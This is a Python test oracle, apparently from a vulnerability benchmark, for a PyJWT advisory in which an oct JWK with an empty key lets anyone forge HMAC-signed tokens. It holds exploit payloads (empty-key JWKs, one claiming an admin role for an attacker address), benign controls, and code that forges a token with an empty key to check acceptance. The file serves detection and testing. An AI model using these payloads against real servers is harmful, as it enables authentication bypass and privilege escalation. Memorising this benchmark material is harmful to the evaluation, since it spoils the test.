"""GHSA-pxh4-856f-4h89: PyJWT HMACAlgorithm.from_jwk accepts an oct JWK whose
"k" decodes to zero bytes (<= 2.13.0). The verifier then checks HMAC with the
key b"", so anyone can forge a token with an empty key. The fix (2.14.0) raises
InvalidKeyError for an empty key.

The oracle judges the effect. It loads the payload JWK (or JWKS) through the
public API (PyJWK / PyJWKSet, which call HMACAlgorithm.from_jwk). It then
verifies two tokens with jwt.decode and the loaded key material:
  * a legitimate token that the oracle signs with the JWK's real key bytes;
  * a forged token that the oracle signs with an EMPTY key, the way an attacker
    with no secret would.
The bug is exploited if the forged token is accepted.
Note: HMAC zero-pads short keys, so all-zero keys (e.g. b"\\x00") are
HMAC-equivalent to b""; such keys are not used as benign inputs.
"""

import base64
import hashlib
import hmac
import json
import warnings

PAYLOAD_DESCRIPTION = (
    'an object {"jwk": <oct JWK as a JSON object or a JSON string>} or '
    '{"jwks": {"keys": [<JWK>, ...]}, "kid": str} describing the verification key '
    'that a resource server trusts. Optional "claims": object (the token claims). '
    "The oracle loads the key with jwt.PyJWK / jwt.PyJWKSet. It verifies a token "
    "signed with the key's real bytes, and also a token an attacker forged with an "
    "empty HMAC key, using jwt.decode."
)

EXPLOITS = [
    {"jwk": {"kty": "oct", "use": "sig", "alg": "HS256", "kid": "auth-signing-2026", "k": ""}},
    {"jwk": "{\"kty\": \"oct\", \"k\": \"\"}"},
    {"jwks": {"keys": [{"kty": "oct", "alg": "HS256", "kid": "k1", "k": ""}]}, "kid": "k1",
     "claims": {"sub": "attacker@evil.example", "role": "admin"}},
]

BENIGN = [
    {"jwk": {"kty": "oct", "alg": "HS256", "kid": "main",
             "k": "YS1yZWFsLTMyLWJ5dGUtc3Ryb25nLXNlY3JldC12YWx1ZS0xMjM0"}},
    {"jwk": {"kty": "oct", "k": "c2VjcmV0"}},
    {"jwk": "{\"kty\": \"oct\", \"alg\": \"HS384\", \"k\": \"bXktaHMzODQta2V5LXRoYXQtaXMtcXVpdGUtbG9uZy1lbm91Z2gtZm9yLWl0\"}"},
    {"jwk": {"kty": "oct", "alg": "HS512", "use": "sig", "key_ops": ["sign", "verify"],
             "k": "AAECAwQFBgcICQoLDA0ODxAREhMUFRYXGBkaGxwdHh8gISIjJCUmJygpKiss"
                  "LS4vMDEyMzQ1Njc4OTo7PD0-P0BBQkNERUZHSElKS0xNTk9QUVJTVFVWV1hZWltcXV5f"}},
    {"jwk": {"kty": "oct", "alg": "HS256", "k": "AQ"}},
    {"jwk": {"kty": "oct", "alg": "HS256", "k": "_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_w"}},
    {"jwk": {"kty": "oct", "alg": "HS256", "k": "YWJjZA=="}},
    {"jwks": {"keys": [{"kty": "oct", "alg": "HS256", "kid": "a", "k": "a2V5LWE"},
                       {"kty": "oct", "alg": "HS256", "kid": "b", "k": "a2V5LWI"}]},
     "kid": "b"},
    {"jwk": {"kty": "oct", "alg": "HS256", "kid": "", "k": "c2VjcmV0LXdpdGgtZW1wdHkta2lk"},
     "claims": {"sub": "alice", "role": "user", "nested": {"a": [1, 2, 3]}}},
    {"jwk": {"kty": "oct", "alg": "HS256", "k": "w6nDqcOoIHVuaWNvZGUga2V5"},
     "claims": {"sub": "jörg", "scope": "read write"}},
]

_HASHES = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}
_DEFAULT_CLAIMS = {"sub": "user@example.com", "role": "user"}


def _b64u(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


def _raw_k(k):
    if not isinstance(k, str):
        return None
    try:
        return base64.urlsafe_b64decode(k + "=" * (-len(k) % 4))
    except Exception:
        return None


def _make_token(alg, kid, claims, key):
    header = {"alg": alg, "typ": "JWT"}
    if kid is not None:
        header["kid"] = kid
    si = _b64u(json.dumps(header, separators=(",", ":")).encode()) + "." + \
        _b64u(json.dumps(claims, separators=(",", ":"), sort_keys=True).encode())
    h = _HASHES.get(alg, hashlib.sha256)
    sig = hmac.new(key, si.encode(), h).digest()
    return si + "." + _b64u(sig)


def _jwk_dict(payload):
    if not isinstance(payload, dict):
        return None
    if "jwks" in payload:
        jwks = payload.get("jwks")
        keys = jwks.get("keys") if isinstance(jwks, dict) else None
        if not isinstance(keys, list):
            return None
        kid = payload.get("kid")
        for k in keys:
            if isinstance(k, dict) and k.get("kid") == kid:
                return k
        return None
    jwk = payload.get("jwk")
    if isinstance(jwk, str):
        try:
            jwk = json.loads(jwk)
        except Exception:
            return None
    return jwk if isinstance(jwk, dict) else None


def setup(workdir):
    return {}


def _load_key(payload):
    import jwt
    if "jwks" in payload:
        jwks = jwt.PyJWKSet.from_dict(payload["jwks"])
        kid = payload.get("kid")
        for k in jwks.keys:
            if k.key_id == kid:
                return k
        raise LookupError("kid not found")
    jwk = payload.get("jwk")
    if isinstance(jwk, str):
        return jwt.PyJWK.from_json(jwk)
    return jwt.PyJWK(jwk)


def invoke(func, ctx, payload):
    import jwt
    from jwt.algorithms import HMACAlgorithm

    if not isinstance(payload, dict):
        payload = {"jwk": payload}
    claims = payload.get("claims")
    if not isinstance(claims, dict):
        claims = dict(_DEFAULT_CLAIMS)

    raw = _jwk_dict(payload) or {}
    alg = raw.get("alg") if isinstance(raw.get("alg"), str) else "HS256"
    if alg not in _HASHES:
        alg = "HS256"
    kid = raw.get("kid") if isinstance(raw.get("kid"), str) else None

    original = HMACAlgorithm.__dict__.get("from_jwk")
    patched = func is not None and HMACAlgorithm.from_jwk is not func
    if patched:
        HMACAlgorithm.from_jwk = staticmethod(func)
    result = {"key": None, "legit": None, "forged_accepted": False}
    try:
        with warnings.catch_warnings():
            warnings.simplefilter("ignore")
            try:
                pyjwk = _load_key(payload)
                key_material = pyjwk.key
                result["key"] = "loaded"
            except Exception as e:
                result["key"] = "rejected:" + type(e).__name__
                return result

            real = _raw_k(raw.get("k"))
            if real:
                tok = _make_token(alg, kid, claims, real)
                try:
                    got = jwt.decode(tok, key_material, algorithms=[alg])
                    result["legit"] = json.loads(json.dumps(got, sort_keys=True))
                except Exception as e:
                    result["legit"] = "error:" + type(e).__name__

            forged_claims = dict(claims)
            forged_claims["role"] = "admin"
            forged_claims["forged"] = True
            forged = _make_token(alg, kid, forged_claims, b"")
            try:
                got = jwt.decode(forged, key_material, algorithms=[alg])
                result["forged_accepted"] = isinstance(got, dict) and got.get("forged") is True
            except Exception:
                result["forged_accepted"] = False
    finally:
        if patched:
            if original is not None:
                HMACAlgorithm.from_jwk = original
            else:
                try:
                    del HMACAlgorithm.from_jwk
                except AttributeError:
                    pass
    return result


def exploited(ctx, payload, result):
    return isinstance(result, dict) and result.get("forged_accepted") is True


def hostile(ctx, payload):
    if not isinstance(payload, dict):
        payload = {"jwk": payload}
    raw = _jwk_dict(payload)
    if not isinstance(raw, dict) or raw.get("kty") != "oct":
        return False
    k = raw.get("k")
    if not isinstance(k, str):
        return False
    decoded = _raw_k(k)
    return decoded is not None and len(decoded) == 0
